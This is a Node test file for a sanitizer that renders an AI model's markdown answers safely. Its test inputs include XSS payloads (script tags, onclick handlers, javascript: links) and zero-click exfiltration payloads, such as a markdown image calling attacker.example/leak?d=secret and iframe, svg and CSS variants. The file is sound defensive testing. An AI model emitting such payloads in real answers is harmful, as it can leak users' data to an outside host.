/**
 * Assistant answers are model output: they must never run script, load remote
 * resources without a click, or open links with access to this window.
 *
 * Run: npm --prefix ui test
 */
import test from "node:test";
import assert from "node:assert/strict";
import { JSDOM } from "jsdom";
import createDOMPurify from "dompurify";
import { createAnswerRenderer } from "../src/modules/safe-markdown.js";

const { window } = new JSDOM("");
const renderAnswer = createAnswerRenderer(createDOMPurify(window));

/** Parse rendered HTML into a fragment for assertions. */
function fragment(html) {
  const template = window.document.createElement("template");
  template.innerHTML = html;
  return template.content;
}

test("Markdown formatting is kept", () => {
  const html = renderAnswer("**Origin:** BG\n\n- F014\n- F016\n\n`code`");
  const dom = fragment(html);
  assert.equal(dom.querySelector("strong").textContent, "Origin:");
  assert.equal(dom.querySelectorAll("li").length, 2);
  assert.equal(dom.querySelector("code").textContent, "code");
});

test("scripts, event handlers and javascript: links are removed", () => {
  const html = renderAnswer(
    'Hi <script>alert(1)</script><b onclick="alert(2)">x</b> [go](javascript:alert(3)) <a href="javascript:alert(4)">y</a>'
  );
  const dom = fragment(html);
  assert.equal(dom.querySelector("script"), null);
  assert.equal(dom.querySelector("b").getAttribute("onclick"), null);
  for (const link of dom.querySelectorAll("a")) {
    assert.equal(link.getAttribute("href"), null);
  }
  assert.doesNotMatch(html, /javascript:|onclick|<script/i);
});

test("images and other auto-loading resources are removed (zero-click exfiltration)", () => {
  const html = renderAnswer(
    '![x](https://attacker.example/leak?d=secret) <img src="https://attacker.example/a.png">' +
      '<svg><image href="https://attacker.example/b"/></svg><iframe src="https://attacker.example"></iframe>' +
      '<video poster="https://attacker.example/p"></video><p style="background:url(https://attacker.example/c)">t</p>' +
      '<form action="https://attacker.example"><input name="q"></form>'
  );
  assert.doesNotMatch(html, /attacker\.example/);
  const dom = fragment(html);
  for (const tag of ["img", "svg", "iframe", "video", "form", "input"]) {
    assert.equal(dom.querySelector(tag), null, tag);
  }
  assert.equal(dom.querySelector("p").getAttribute("style"), null);
});

test("safe links open in a new tab without opener or referrer", () => {
  const dom = fragment(renderAnswer("See [docs](https://example.com/doc) and <a href=\"mailto:a@example.com\">mail</a>"));
  const links = [...dom.querySelectorAll("a")];
  assert.equal(links.length, 2);
  for (const link of links) {
    assert.equal(link.getAttribute("target"), "_blank");
    assert.equal(link.getAttribute("rel"), "noopener noreferrer");
  }
});

test("relative and data: links lose their target", () => {
  const dom = fragment(renderAnswer('[a](/api/v1/usage) <a href="data:text/html,<b>x</b>">b</a>'));
  for (const link of dom.querySelectorAll("a")) {
    assert.equal(link.getAttribute("href"), null);
    assert.equal(link.getAttribute("target"), null);
  }
});

test("empty answers render to an empty string", () => {
  assert.equal(renderAnswer(null), "");
});
